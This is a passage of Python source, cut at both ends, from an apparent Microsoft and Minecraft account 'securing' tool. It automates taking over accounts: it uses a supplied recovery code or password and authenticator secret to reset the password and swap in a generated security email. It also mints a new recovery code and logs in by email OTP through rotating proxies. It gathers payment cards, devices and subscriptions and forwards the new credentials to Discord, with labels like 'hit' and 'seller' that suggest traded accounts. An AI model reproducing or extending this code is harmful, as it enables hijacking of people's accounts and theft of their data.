            "account_id": account_id,
            "minecraft": {"name": row.get("mc_name") or "No Minecraft"},
            "totp_only": True,
            "auth_secret": auth_secret,
        }

    try:
        account, session = await run_with_proxy_retry(
            session,
            _otp_login,
            new_session=_new_session,
            attempts=4,
            rotate_ssid_after=2,
            label="totp-otp-login",
            email=email,
        )
        if isinstance(account, dict) and account.get("failed"):
            if account.get("totp_stage") == "add_authenticator":
                account.setdefault("account_id", account_id)
            else:
                otp_reason = str(account.get("reason") or "Email OTP login failed.")
                _progress("Email OTP failed — trying password login…")
                try:
                    await close_session(session)
                except Exception:
                    pass
                session = _new_session()
                pw_account, session = await run_with_proxy_retry(
                    session,
                    _password_login,
                    new_session=_new_session,
                    attempts=4,
                    rotate_ssid_after=2,
                    label="totp-password-login",
                    email=email,
                )
                if isinstance(pw_account, dict) and pw_account.get("failed"):
                    pw_reason = str(pw_account.get("reason") or "Password login failed.")
                    if pw_account.get("totp_stage") == "add_authenticator":
                        pw_account["reason"] = pw_reason
                    elif "email verification" in pw_reason.lower() or "i5600" in pw_reason.lower():
                        pw_account["reason"] = (
                            f"{otp_reason} Password login also requires the same "
                            "email OTP, so it cannot bypass the block."
                        )
                    else:
                        pw_account["reason"] = f"{otp_reason} Password fallback: {pw_reason}"
                    pw_account["account_id"] = account_id
                account = pw_account
    except Exception as exc:
        logging.exception("add_totp_secure failed for %s", email)
        reason = format_exception_reason(exc)
        if is_proxy_transport_error(exc):
            reason = f"Network/proxy error ({reason}). Retry adding authenticator."
        return _failure_result(
            email,
            reason,
            security_email=security_email,
            password=password,
            recovery_code=recovery_code,
            error=reason,
            credentials_changed=False,
        )
    finally:
        try:
            await close_session(session)
        except Exception:
            pass

    if isinstance(account, dict) and account.get("failed"):
        account.setdefault("account_id", account_id)
        return account
    if not account:
        return _failure_result(
            email,
            "Login failed.",
            security_email=security_email,
            password=password,
            recovery_code=recovery_code,
            error="no login result",
            credentials_changed=False,
        )
    return account


async def recovery_secure(
    email: str,
    method: str,
    data: dict,
    on_credentials: CredentialsNotify | None = None,
    *,
    security_email: str | None = None,
    new_password: str | None = None,
    primary_alias: str | None = None,
    proxy: str | None = None,
    otp_provider=None,
    on_progress=None,
) -> dict:

    def _progress(message: str) -> None:
        if on_progress is None:
            return
        try:
            on_progress(message)
        except Exception:
            logging.exception("recovery_secure progress callback failed")

    if otp_provider is not None:
        from securing.utils.cookies.get_email_code import set_otp_provider

        set_otp_provider(otp_provider)

    resolved_proxy = proxy
    try:
        from securing.utils.proxy import ensure_healthy_account_proxy

        resolved_proxy = await ensure_healthy_account_proxy(
            email, proxy_line=proxy
        )
    except Exception as exc:
        logging.warning("secure proxy preflight failed for %s: %s", email, exc)

    def _new_session():
        return get_session(proxy_line=resolved_proxy, email=email)

    session = _new_session()

    account = {
        "microsoft": {
            "email": email,
            "security_email": "Couldn't Change!",
            "password": "Couldn't Change!",
            "recovery_code": "Couldn't Change!",
            "auth_secret": "Disabled",
            "firstName": "Failed to Get",
            "lastName": "Failed to Get",
            "fullName": "Failed to Get",
            "region": "Failed to Get",
            "birthday": "Failed to Get",
            "language": "Failed to Get",
            "family": [],
            "devices": [],
            "cards": [],
            "subscriptions": {
                "active": [], 
                "canceled": [], 
                "commercial": []
            },
            "phones": [],
        },
        "minecraft": {
            "name": "No Minecraft",
            "method": "Not purchased",
            "gamertag": "Not Found",
            "uchange": "0 Days",
            "capes": "No capes",
            "SSID": False
        }
    }

    initialTime = time()
    print("[~] - Logging in session...")

    match method:
        case "rcode":
            _progress("Checking Microsoft account lock status…")
            lock_reason = await get_account_lock_reason(email)
            if lock_reason:
                return _failure_result(
                    email,
                    f"Cannot secure: {lock_reason}",
                    error=lock_reason,
                )

            _progress("Preparing new security email and password…")
            sname = uuid.uuid4().hex[:16]
            # Letters+digits, mixed case — no symbols
            if new_password and str(new_password).strip():
                password = str(new_password).strip()
                print("[+] - Using provided password")
            else:
                password = generate_ms_password(14)
            custom_security_email = bool(security_email and str(security_email).strip())
            if custom_security_email:
                security_email = str(security_email).strip()
                print(f"[+] - Using provided security email ({security_email})")
            else:
                try:
                    with open("config/config.json", "r") as _cfg_f:
                        _domain = (json.load(_cfg_f).get("domain") or config["domain"]).strip()
                except Exception:
                    _domain = config["domain"]
                security_email = f"{sname}@{_domain}"
                print(f"[+] - Generated Security Email ({security_email})")

                with DBConnection() as database:
                    database.add_security_email(security_email, password)

            new_recovery_code = None
            try:
                _progress("Verifying recovery code and resetting Microsoft credentials…")
                # Proxy TLS flakes (ConnectError) — retry; after 2 fails mint a new sticky SSID.
                try:
                    new_recovery_code, session = await run_with_proxy_retry(
                        session,
                        lambda s: recover(
                            session=s,
                            email=email,
                            recovery_code=data["recovery_code"],
                            new_email=security_email,
                            new_password=password,
                        ),
                        new_session=_new_session,
                        attempts=4,
                        rotate_ssid_after=2,
                        label="recover",
                        email=email,
                    )
                except RecoverError as exc:
                    return _failure_result(
                        email,
                        exc.reason,
                        security_email=security_email if exc.credentials_changed else None,
                        password=password if exc.credentials_changed else None,
                        recovery_code=data.get("recovery_code"),
                        error=exc.reason,
                        credentials_changed=exc.credentials_changed,
                    )
                except Exception as exc:
                    if is_proxy_transport_error(exc):
                        return _failure_result(
                            email,
                            f"Network error during recovery ({exc.__class__.__name__}). Retry the account.",
                            recovery_code=data.get("recovery_code"),
                            error=str(exc) or exc.__class__.__name__,
                            credentials_changed=False,
                        )
                    raise

                if not new_recovery_code or new_recovery_code == "invalid":
                    return _failure_result(
                        email,
                        "Recovery failed — Microsoft did not return a new recovery code.",
                        recovery_code=data.get("recovery_code"),
                        error="recover() returned empty/invalid",
                        credentials_changed=False,
                    )

                _progress("Recovery succeeded — new recovery code received")
                print("[+] - Changed password and recovery code")
                print(f"[+] - New recovery code: {new_recovery_code}")
                print(f"[+] - Security email: {security_email}")
                print(f"[+] - Password: {password}")

                # DM / notify credentials IMMEDIATELY — polish/OTP can hang later
                # and previously left users with no Discord output after RecoverUser.
                await _notify_credentials(
                    on_credentials,
                    {
                        "email": email,
                        "security_email": security_email,
                        "password": password,
                        "recovery_code": new_recovery_code,
                    },
                )

                _progress("Reconnecting and verifying the new password…")
                # Drop the recovery jar — account.live.com + login.live.com leave
                # duplicate MSCC cookies that crash httpx. Fresh session for OTP login.
                await close_session(session)
                session = _new_session()

                # Soft verify only — never abort recovery on flaky check.
                try:
                    pwd_status = await verify_password_works(session, email, password)
                except Exception as exc:
                    if is_proxy_transport_error(exc):
                        logging.warning(
                            "Password verify proxy error for %s — rotating SSID and retrying once",
                            email,
                        )
                        await close_session(session)
                        session = _new_session()
                        try:
                            pwd_status = await verify_password_works(session, email, password)
                        except Exception:
                            logging.exception("Password verify raised for %s", email)
                            pwd_status = "unknown"
                    else:
                        logging.exception("Password verify raised for %s", email)
                        pwd_status = "unknown"

                if pwd_status == "ok":
                    print("[+] - Password verified OK")
                elif pwd_status == "bad":
                    # RecoverUser often rotates RC while ignoring password.
                    # Fix immediately via security-email OTC → ResetPassword
                    # (passwordchange.har) — does not burn the new recovery code.
                    print(
                        "[!] - Password did NOT stick after RecoverUser — "
                        "trying security-email OTP ResetPassword"
                    )
                    logging.error(
                        "Password not applied for %s after RecoverUser — "
                        "trying OTP ResetPassword",
                        email,
                    )
                    try:
                        from securing.utils.security.force_password import (
                            force_password_via_otp,
                        )

                        forced_pwd, forced_ok = await force_password_via_otp(
                            email=email,
                            security_email=security_email,
                            preferred_password=password,
                            session=session,
                        )
                        if forced_ok:
                            password = forced_pwd
                            pwd_status = "ok"
                            print("[+] - Password stuck via OTP ResetPassword")
                        else:
                            password = f"{forced_pwd} (UNVERIFIED — may not work)"
                            print(
                                "[!] - OTP ResetPassword did not verify — "
                                "will retry after login via ensure_password_verified"
                            )
                    except Exception:
                        logging.exception(
                            "OTP ResetPassword force failed for %s", email
                        )
                        password = f"{password} (UNVERIFIED — may not work)"
                else:
                    # Inconclusive (rate-limit) — one longer settle before continuing.
                    # Do NOT mark UNVERIFIED; post-login ensure_password_verified
                    # will force if login later proves the password is bad.
                    print("[~] - Password verify inconclusive — delayed re-check…")
                    try:
                        pwd_status2 = await verify_password_works(
                            session, email, password, settle_delay=10.0
                        )
                    except Exception:
                        pwd_status2 = "unknown"
                    if pwd_status2 == "ok":
                        pwd_status = "ok"
                        print("[+] - Password verified OK on delayed re-check")
                    elif pwd_status2 == "bad":
                        print(
                            "[!] - Delayed re-check BAD — "
                            "trying security-email OTP ResetPassword"
                        )
                        try:
                            from securing.utils.security.force_password import (
                                force_password_via_otp,
                            )

                            forced_pwd, forced_ok = await force_password_via_otp(
                                email=email,
                                security_email=security_email,
                                preferred_password=password,
                                session=session,
                            )
                            if forced_ok:
                                password = forced_pwd
                                pwd_status = "ok"
                            else:
                                password = f"{forced_pwd} (UNVERIFIED — may not work)"
                                pwd_status = "bad"
                        except Exception:
                            password = f"{password} (UNVERIFIED — may not work)"
                            pwd_status = "bad"
                    else:
                        print("[~] - Password verify still inconclusive (continuing)")

                rextra = {
                    "security_email": security_email,
                    "password": password,
                    "recovery_code": new_recovery_code,
                }
                if primary_alias:
                    rextra["primary_alias"] = primary_alias

                # OTP-first after RecoverUser. Password login right after recover
                # often triggers MS "unusual sign-in" / confirm interrupts that
                # poison later SA elevation; security-email OTP usually does not.
                # Password is the fallback when OTP mail does not arrive (30s).
                account = None
                from securing.utils.security.force_password import strip_unverified

                login_password = strip_unverified(password)

                async def _otp_login(s):
                    import time as _time

                    # Initial OTP request + resends if mail is slow.
                    # RecoverUser traffic often delays security-email delivery —
                    # give it more time before falling back to password.
                    max_otp_rounds = 3
                    otp_timeout_s = 60
                    code = None
                    flowtoken = None
                    last_auth_error = None

                    for round_i in range(1, max_otp_rounds + 1):
                        _progress("Requesting Microsoft login code…")
                        info = await send_auth(s, email, security_email)
                        flowtoken, auth_error = _flowtoken_from_auth(info)
                        if auth_error:
                            last_auth_error = auth_error
                            # Authenticator / no email proof — don't burn OTP waits
                            return _failure_result(
                                email,
                                auth_error,
                                security_email=security_email,
                                password=password,
                                recovery_code=new_recovery_code,
                                credentials_changed=True,
                            )

                        _progress(
                            f"Waiting for OTP code ({otp_timeout_s}s) — enter the code in the dashboard when it arrives"
                        )
                        since = _time.time()
                        print(
                            f"[~] - Getting email code (OTP round {round_i}/"
                            f"{max_otp_rounds}, {otp_timeout_s}s)..."
                        )
                        code = await get_email_code(
                            security_email, timeout=otp_timeout_s, since=since
                        )
                        print(f"Got code - {code}")
                        if code:
                            break
                        if round_i < max_otp_rounds:
                            print(
                                f"[!] - OTP not received in {otp_timeout_s}s — "
                                "requesting another code..."
                            )

                    if not code:
                        return _failure_result(
                            email,
                            last_auth_error
                            or (
                                f"Timed out waiting for OTP after {max_otp_rounds} "
                                "sends at the new security email."
                            ),
                            security_email=security_email,
                            password=password,
                            recovery_code=new_recovery_code,
                            credentials_changed=True,
                            fallback_password=True,
                        )

                    live = await livedata(s)
                    ppft = live["ppft"]

                    _progress("Logging in with email OTP…")
                    return await startSecuringAccount(
                        session=s,
                        email=email,
                        device=flowtoken,
                        ppft=ppft,
                        code=code,
                        recovery=False,
                        rextra=rextra,
                        command=True,
                        primary_alias=primary_alias,
                        on_progress=on_progress,
                    )

                print("[~] - Logging in via security-email OTP (password is fallback)...")
                _progress("Logging in via security-email OTP…")
                await close_session(session)
                session = _new_session()

                try:
                    account, session = await run_with_proxy_retry(
                        session,
                        _otp_login,
                        new_session=_new_session,
                        attempts=4,
                        rotate_ssid_after=2,
                        label="otp-login",
                        email=email,
                    )
                except Exception as exc:
                    if is_proxy_transport_error(exc):
                        logging.warning(
                            "otp path proxy exhausted for %s — falling back to password",
                            email,
                        )
                        account = _failure_result(
                            email,
                            f"Network error during OTP login ({exc.__class__.__name__}).",
                            security_email=security_email,
                            password=password,
                            recovery_code=new_recovery_code,
                            error=str(exc) or exc.__class__.__name__,
                            credentials_changed=True,
                            fallback_password=True,
                        )
                        await close_session(session)
                        session = _new_session()
                    else:
                        raise

                if (
                    isinstance(account, dict)
                    and account.get("failed")
                    and account.get("fallback_password")
                    and login_password
                ):
                    # Skip password fallback when verify already proved BAD —
                    # that only burns attempts and yields "no MSAAUTH".
                    if pwd_status == "bad" or "UNVERIFIED" in str(password):
                        logging.warning(
                            "OTP failed for %s and password is UNVERIFIED/bad — "
                            "trying one RecoverUser password force before give-back",
                            email,
                        )
                        print(
                            "[!] - Security-email OTP failed; password verify was "
                            f"{pwd_status} — forcing RecoverUser password retry…"
                        )
                        try:
                            from securing.utils.security.force_password import (
                                force_password_after_recover,
                                strip_unverified,
                            )

                            forced_pwd, forced_rc, forced_ok = await force_password_after_recover(
                                session,
                                email=email,
                                security_email=security_email,
                                recovery_code=new_recovery_code,
                                preferred_password=strip_unverified(password),
                                max_attempts=3,
                            )
                            if forced_rc:
                                new_recovery_code = forced_rc
                            if forced_pwd:
                                password = forced_pwd
                            if forced_ok:
                                print(
                                    "[+] - Forced password stuck after OTP failure — "
                                    "retrying password login"
                                )
                                await close_session(session)
                                session = _new_session()

                                async def _pwd_login_after_force(s):
                                    return await _secure_after_password_login(
                                        s,
                                        email,
                                        forced_pwd,
                                        {
                                            "security_email": security_email,
                                            "password": forced_pwd,
                                            "recovery_code": new_recovery_code,
                                            **({"primary_alias": primary_alias} if primary_alias else {}),
                                        },
                                        elapsed=time() - initialTime,
                                        on_progress=on_progress,
                                    )

                                try:
                                    account, session = await run_with_proxy_retry(
                                        session,
                                        _pwd_login_after_force,
                                        new_session=_new_session,
                                        attempts=4,
                                        rotate_ssid_after=2,
                                        label="password-login-after-force",
                                        email=email,
                                    )
                                    if isinstance(account, dict):
                                        # Success or reject-with-creds — keep as-is
                                        return account
                                except Exception as force_login_exc:
                                    logging.warning(
                                        "password login after force failed for %s: %s",
                                        email,
                                        force_login_exc,
                                    )
                            else:
                                password = f"{strip_unverified(password)} (UNVERIFIED — may not work)"
                        except Exception as force_exc:
                            logging.exception(
                                "force_password_after_recover failed for %s", email
                            )
                            print(
                                f"[X] - Force password retry failed "
                                f"({force_exc.__class__.__name__})"
                            )

                        return _failure_result(
                            email,
                            "Security-email OTP did not arrive and password did not "
                            "stick after RecoverUser. Use the recovery code below "
                            "to sign in / reset, then resubmit if needed.",
                            security_email=security_email,
                            password=password,
                            recovery_code=new_recovery_code,
                            credentials_changed=True,
                        )

                    logging.warning(
                        "OTP path failed for %s (%s) — falling back to password login"
                        " (pwd_status=%s)",
                        email,
                        account.get("error") or account.get("reason"),
                        pwd_status,
                    )
                    print(
                        "[!] - Security-email OTP failed after resend; "
                        f"falling back to password login (verify={pwd_status})..."
                    )
                    await close_session(session)
                    session = _new_session()

                    async def _pwd_login(s):
                        return await _secure_after_password_login(
                            s,
                            email,
                            login_password,
                            {**rextra, "password": login_password},
                            elapsed=time() - initialTime,
                            on_progress=on_progress,
                        )

                    try:
                        account, session = await run_with_proxy_retry(
                            session,
                            _pwd_login,
                            new_session=_new_session,
                            attempts=4,
                            rotate_ssid_after=2,
                            label="password-login",
                            email=email,
                        )
                    except Exception as exc:
                        if is_proxy_transport_error(exc):
                            return _failure_result(
                                email,
                                f"Network error during password login "
                                f"({exc.__class__.__name__}). "
                                "Credentials above are valid — retry securing.",
                                security_email=security_email,
                                password=password,
                                recovery_code=new_recovery_code,
                                error=str(exc) or exc.__class__.__name__,
                                credentials_changed=True,
                            )
                        raise

                if isinstance(account, dict) and account.get("failed"):
                    # Keep reject embeds from startSecuringAccount (include sunny@ primary).
                    # Re-wrapping via _failure_result without primary_email was wiping it.
                    if account.get("hit_embed") or account.get("seller_embed"):
                        ms = account.get("microsoft") or {}
                        if not ms.get("security_email") and security_email:
                            ms["security_email"] = security_email
                        if not ms.get("password") and password:
                            ms["password"] = password
                        if not ms.get("recovery_code") and new_recovery_code:
                            ms["recovery_code"] = new_recovery_code
                        account["microsoft"] = ms
                        account["credentials_changed"] = True
                        return account
                    ms = account.get("microsoft") or {}
                    return _failure_result(
                        email,
                        account.get(
                            "reason",
                            "Login or securing failed after recovery code reset.",
                        ),
                        security_email=ms.get("security_email") or security_email,
                        password=ms.get("password") or password,
                        recovery_code=ms.get("recovery_code") or new_recovery_code,
                        error=account.get("error") or account.get("reason"),
                        credentials_changed=True,
                        primary_email=ms.get("email"),
                    )

                if not account:
                    return _failure_result(
                        email,
                        "Login or securing failed after recovery code reset.",
                        security_email=security_email,
                        password=password,
                        recovery_code=new_recovery_code,
                        error="startSecuringAccount returned no account data.",
                        credentials_changed=True,
                    )

                return account
            except Exception as exc:
                logging.exception("recovery_secure rcode failed for %s", email)
                if new_recovery_code:
                    # Surface a readable reason — never dump bare AttributeError.group
                    # (httpx ReadTimeout often has empty str(exc) → blank Discord text)
                    reason = format_exception_reason(exc)
                    where = ""
                    try:
                        import traceback as _tb
                        frames = _tb.extract_tb(exc.__traceback__)
                        if frames:
                            fr = frames[-1]
                            where = f" ({fr.filename.rsplit('/', 1)[-1]}:{fr.lineno})"
                    except Exception:
                        pass
                    if is_proxy_transport_error(exc):
                        reason = (
                            f"Network/proxy error ({reason}). "
                            "Credentials above are valid — retry securing."
                        )
                    elif "has no attribute 'group'" in reason:
                        reason = (
                            f"Parser missed a field{where}. "
                            "Recovery already completed — credentials above are valid; retry securing."
                        )
                    else:
                        reason = f"{reason}{where}"
                    return _failure_result(
                        email,
                        f"Securing step failed: {reason}",
                        security_email=security_email,
                        password=password,
                        recovery_code=new_recovery_code,
                        error=reason,
                        credentials_changed=True,
                    )
                raise
            finally:
                await close_session(session)

        case "finish":
            # Complete securing when RecoverUser already succeeded earlier
            # (e.g. flow interrupted or RecoverUser now rejects duplicate reset).
            _progress("Checking Microsoft account lock status…")
            lock_reason = await get_account_lock_reason(email)
            if lock_reason:
                return _failure_result(
                    email,
                    f"Cannot secure: {lock_reason}",
                    error=lock_reason,
                )

            existing_security_email = (data.get("security_email") or "").strip()
            existing_password = (data.get("password") or "").strip()
            existing_rc = (data.get("recovery_code") or "").strip()
            existing_totp = (data.get("totp_secret") or "").strip()
            if not existing_security_email or not existing_password or not existing_rc:
                return _failure_result(
                    email,
                    "Missing current password, security email, or recovery code.",
                    error="missing finish fields",
                )

            rextra = {
                "security_email": existing_security_email,
                "password": existing_password,
                "recovery_code": existing_rc,
            }
            if primary_alias:
                rextra["primary_alias"] = primary_alias

            import time as _time
            try:
                account = None
                if existing_totp:
                    _progress("Logging in with password + authenticator…")
                    try:
                        await close_session(session)
                    except Exception:
                        pass
                    session = _new_session()

                    async def _pwd_first_login(s):
                        return await _secure_after_password_login(
                            s,
                            email,
                            existing_password,
                            rextra,
                            elapsed=time() - initialTime,
                            on_progress=on_progress,
                            totp_secret=existing_totp or None,
                            use_authenticator=True,
                        )

                    account, session = await run_with_proxy_retry(
                        session,
                        _pwd_first_login,
                        new_session=_new_session,
                        attempts=4,
                        rotate_ssid_after=2,
                        label="finish-password-login",
                        email=email,
                    )
                    if (
                        isinstance(account, dict)
                        and account.get("failed")
                        and (
                            account.get("fallback_otp")
                            or not account.get("credentials_changed")
                        )
                    ):
                        print(
                            "[!] - Password login failed — falling back to "
                            "security-email OTP"
                        )
                        try:
                            await close_session(session)
                        except Exception:
                            pass
                        session = _new_session()
                        account = None
                if not account:
                    _progress("Logging in via security-email OTP…")

                    async def _otp_login(s):
                        max_otp_rounds = 3
                        otp_timeout_s = 60
                        code = None
                        flowtoken = None
                        last_auth_error = None
                        for round_i in range(1, max_otp_rounds + 1):
                            _progress("Requesting Microsoft login code…")
                            info = await send_auth(s, email, existing_security_email)
                            flowtoken, auth_error = _flowtoken_from_auth(info)
                            if auth_error:
                                last_auth_error = auth_error
                                return _failure_result(
                                    email,
                                    auth_error,
                                    security_email=existing_security_email,
                                    password=existing_password,
                                    recovery_code=existing_rc,
                                    credentials_changed=True,
                                )
                            _progress(
                                f"Waiting for OTP code ({otp_timeout_s}s) — enter the code in the dashboard when it arrives"
                            )
                            since = _time.time()
                            code = await get_email_code(
                                existing_security_email, timeout=otp_timeout_s, since=since
                            )
                            print(f"Got code - {code}")
                            if code:
                                break
                            if round_i < max_otp_rounds:
                                print(
                                    f"[!] - OTP not received in {otp_timeout_s}s — "
                                    "requesting another code..."
                                )

                        if not code:
                            return _failure_result(
                                email,
                                last_auth_error
                                or (
                                    f"Timed out waiting for OTP after {max_otp_rounds} "
                                    "sends at the security email."
                                ),
                                security_email=existing_security_email,
                                password=existing_password,
                                recovery_code=existing_rc,
                                credentials_changed=True,
                                fallback_password=True,
                            )

                        live = await livedata(s)
                        ppft = live["ppft"]
                        _progress("Logging in with email OTP…")
                        return await startSecuringAccount(
                            session=s,
                            email=email,
                            device=flowtoken,
                            ppft=ppft,
                            code=code,
                            recovery=False,
                            rextra=rextra,
                            command=True,
                            primary_alias=primary_alias,
                            on_progress=on_progress,
                        )

                    account, session = await run_with_proxy_retry(
                        session,
                        _otp_login,
                        new_session=_new_session,
                        attempts=4,
                        rotate_ssid_after=2,
                        label="finish-otp-login",
                        email=email,
                    )

                if (
                    isinstance(account, dict)
                    and account.get("failed")
                    and account.get("fallback_password")
                    and existing_password
                ):
                    _progress("OTP failed — logging in with current password…")
                    await close_session(session)
                    session = _new_session()

                    async def _pwd_login(s):
                        return await _secure_after_password_login(
                            s,
                            email,
                            existing_password,
                            rextra,
                            elapsed=time() - initialTime,
                            on_progress=on_progress,
                        )

                    account, session = await run_with_proxy_retry(
                        session,
                        _pwd_login,
                        new_session=_new_session,
                        attempts=4,
                        rotate_ssid_after=2,
                        label="finish-password-login",
                        email=email,
                    )

                if isinstance(account, dict) and account.get("failed"):
                    if account.get("hit_embed") or account.get("seller_embed"):
                        _ms = account.get("microsoft") or {}
                        await _notify_credentials(
                            on_credentials,
                            {
                                "email": _ms.get("email") or email,
                                "security_email": (
                                    _ms.get("security_email")
                                    or existing_security_email
                                ),
                                "password": _ms.get("password") or existing_password,
                                "recovery_code": (
                                    _ms.get("recovery_code") or existing_rc
                                ),
                                "auth_secret": _ms.get("auth_secret"),
                            },
                        )
                        return account
                    return _failure_result(
                        email,
                        account.get("reason") or "Login or securing failed.",
                        security_email=existing_security_email,
                        password=existing_password,
                        recovery_code=existing_rc,
                        error=account.get("error") or account.get("reason"),
                        credentials_changed=True,
                    )
                if not account:
                    return _failure_result(
                        email,
                        "Login or securing failed.",
                        security_email=existing_security_email,
                        password=existing_password,
                        recovery_code=existing_rc,
                        error="finish flow returned no account data",
                        credentials_changed=True,
                    )
                return account
            except Exception as exc:
                logging.exception("recovery_secure finish failed for %s", email)
                reason = format_exception_reason(exc)
                if is_proxy_transport_error(exc):
                    reason = f"Network/proxy error ({reason}). Retry finishing securing."
                return _failure_result(
                    email,
                    f"Securing step failed: {reason}",
                    security_email=existing_security_email,
                    password=existing_password,
                    recovery_code=existing_rc,
                    error=reason,
                    credentials_changed=True,
                )
            finally:
                await close_session(session)

        case "authpwd":
            # Password + authenticator TOTP login, then secure(recovery=True)
            # which mints RC → RecoverUser (new pwd / security email).
            # Parity with rcode: proxy retry, filters, ban checks, give-back, session close.
            lock_reason = await get_account_lock_reason(email)
            if lock_reason:
                return _failure_result(
                    email,
                    f"Cannot secure: {lock_reason}",
                    error=lock_reason,
                )

            seller_password = (data.get("password") or "").strip()
            auth_secret = (data.get("auth_secret") or "").strip()
            if not seller_password or not auth_secret:
                return _failure_result(
                    email,
                    "Missing password or authenticator secret",
                    error="missing authpwd fields",
                )

            try:
                async def _totp_login(s):
                    result = await login_authenticator(
                        session=s,
                        email=email,
                        data={"password": seller_password, "auth_secret": auth_secret},
                    )
                    if result is not True:
                        reason = (
                            result
                            if isinstance(result, str) and result
                            else "invalid credentials"
                        )
                        return _failure_result(
                            email,
                            reason if reason != "invalid" else "invalid credentials",
                            password=seller_password,
                            error=reason,
                        )
                    return True

                login_ok, session = await run_with_proxy_retry(
                    session,
                    _totp_login,
                    new_session=_new_session,
                    attempts=4,
                    rotate_ssid_after=2,
                    label="authpwd-login",
                    email=email,
                )
                if isinstance(login_ok, dict) and login_ok.get("failed"):
                    return login_ok

                print("[~] - Authenticator login OK — securing account…")
                # Seed seller credentials so proofs MFA (i5600) can try password
                # before recovery code / security email exist.
                account["microsoft"]["password"] = seller_password
                account["microsoft"]["auth_secret"] = auth_secret

                # Re-secure of an already-hit account: seed prior RC / security
                # email from DB. MS often blocks GetOneTimeCode on i5600 (203/204);
                # having recovery lets secure() soft-skip proofs and still RecoverUser.
                try:
                    with DBConnection() as database:
                        prior = database.get_secured_account_by_email(email)
                    if prior:
                        ms = account["microsoft"]
                        prior_rc = str(prior.get("recovery_code") or "").strip()
                        prior_sec = str(prior.get("security_email") or "").strip()
                        prior_pwd = str(prior.get("password") or "").strip()
                        if prior_rc and prior_rc not in (
                            "Couldn't Change!",
                            "Failed to generate",
                        ):
                            ms["recovery_code"] = prior_rc
                            print(
                                f"[~] - Seeded prior recovery code from DB "
                                f"({prior_rc[:8]}…)"
                            )
                        if prior_sec and "@" in prior_sec and prior_sec != "Couldn't Change!":
                            ms["security_email"] = prior_sec
                            print(f"[~] - Seeded prior security email from DB ({prior_sec})")
                        # Seller TOTP password may be stale after a prior RecoverUser —
                        # keep seller_password for login, but stash secured pwd for MFA.
                        if prior_pwd and prior_pwd not in ("Couldn't Change!", "Unknown"):
                            ms["secured_password"] = prior_pwd
                except Exception:
                    logging.exception(
                        "authpwd: failed seeding prior secured creds for %s", email
                    )

                # Login already has proxy retry; secure() used to run once and soft-fail
                # on the first ConnectError (Bamboozled sunny906 resubmit). Retry on the
                # same session, then re-login on a fresh sticky SSID and try again.
                dsecured = None
                last_secure_exc: BaseException | None = None
                secure_attempts = 4
                for secure_try in range(1, secure_attempts + 1):
                    try:
                        if secure_try > 1:
                            print(
                                f"[!] - authpwd secure() retry {secure_try}/{secure_attempts}"
                                " — fresh sticky + re-login…"
                            )
                            await close_session(session)
                            session = _new_session()
                            login_ok, session = await run_with_proxy_retry(
                                session,
                                _totp_login,
                                new_session=_new_session,
                                attempts=4,
                                rotate_ssid_after=2,
                                label="authpwd-relogin",
                                email=email,
                            )
                            if isinstance(login_ok, dict) and login_ok.get("failed"):
                                return login_ok
                        dsecured = await secure(
                            session=session,
                            recovery=True,
                            account_info=account,
                            command=True,
                        )
                        last_secure_exc = None
                        break
                    except Exception as exc:
                        last_secure_exc = exc
                        if (
                            is_proxy_transport_error(exc)
                            and secure_try < secure_attempts
                        ):
                            logging.warning(
                                "authpwd secure() %s for %s (attempt %s/%s) — retrying",
                                exc.__class__.__name__,
                                email,
                                secure_try,
                                secure_attempts,
                            )
                            print(
                                f"[!] - authpwd secure() {exc.__class__.__name__} "
                                f"({secure_try}/{secure_attempts}) — retrying…"
                            )
                            await asyncio.sleep(1.5 * secure_try)
                            continue
                        break

                if last_secure_exc is not None:
                    exc = last_secure_exc
                    logging.exception("authpwd secure() crashed for %s", email)
                    ms = (account.get("microsoft") or {})
                    primary = str(ms.get("email") or "").strip() or email
                    replaced = ms.get("primary_alias_replaced") is True or (
                        primary.lower() != email.lower()
                    )
                    creds_changed = (
                        bool(
                            ms.get("recovery_code")
                            and ms.get("recovery_code")
                            not in ("Couldn't Change!", "Failed to generate", None)
                        )
                        or bool(
                            ms.get("security_email")
                            and ms.get("security_email") not in ("Couldn't Change!", None)
                        )
                        or replaced
                    )
                    reason = format_exception_reason(exc)
                    if is_proxy_transport_error(exc):
                        reason = (
                            f"Network/proxy error ({reason}). "
                            "Retry securing — credentials may already have changed."
                        )
                    return _failure_result(
                        email,
                        f"Securing step failed: {reason}",
                        security_email=ms.get("security_email") if creds_changed else None,
                        password=ms.get("password") if creds_changed else seller_password,
                        recovery_code=ms.get("recovery_code") if creds_changed else None,
                        error=reason,
                        credentials_changed=creds_changed,
                        primary_email=primary,
                        primary_alias_replaced=replaced,
                    )

                if not dsecured or not isinstance(dsecured, dict):
                    ms = (account.get("microsoft") or {})
                    primary = str(ms.get("email") or "").strip() or email
                    replaced = ms.get("primary_alias_replaced") is True
                    return _failure_result(
                        email,
                        "Login or securing failed after authenticator login.",
                        password=seller_password,
                        error="secure() returned no account data",
                        primary_email=primary,
                        primary_alias_replaced=replaced,
                        credentials_changed=replaced,
                    )

                ms = dsecured.get("microsoft") or {}
                new_rc = str(ms.get("recovery_code") or "").strip()
                new_sec = str(ms.get("security_email") or "").strip()
                new_pwd = str(ms.get("password") or "").strip()
                creds_ready = (
                    new_rc
                    and new_rc not in ("Couldn't Change!", "Failed to generate", "invalid")
                    and new_sec
                    and new_sec not in ("Couldn't Change!", "Unknown")
                )
                if creds_ready:
                    await _notify_credentials(
                        on_credentials,
                        {
                            "email": email,
                            "security_email": new_sec,
                            "password": new_pwd,
                            "recovery_code": new_rc,
                        },
                    )

                reject = rejection_reason(dsecured)
                if reject:
                    print(f"[X] - Rejected account: {reject}")
                    logging.warning("Rejected authpwd account %s: %s", email, reject)
                    return _failure_result(
                        email,
                        reject,
                        security_email=ms.get("security_email"),
                        password=ms.get("password") or seller_password,
                        recovery_code=ms.get("recovery_code"),
                        credentials_changed=True,
                        primary_email=ms.get("email") or email,
                    )

                from securing.ban_checks import apply_ban_checks

                ban_reject = await apply_ban_checks(dsecured)
                if ban_reject:
                    print(f"[X] - Banned account: {ban_reject}")
                    logging.warning("Ban-check rejected authpwd %s: %s", email, ban_reject)
                    return _failure_result(
                        email,
                        ban_reject,
                        security_email=ms.get("security_email"),
                        password=ms.get("password") or seller_password,
                        recovery_code=ms.get("recovery_code"),
                        credentials_changed=True,
                        primary_email=ms.get("email") or email,
                    )

                if not creds_ready:
                    primary = str(ms.get("email") or "").strip() or email
                    replaced = ms.get("primary_alias_replaced") is True or (
                        primary.lower() != email.lower()
                    )
                    return _failure_result(
                        email,
                        "Securing failed — recovery code / security email were not set.",
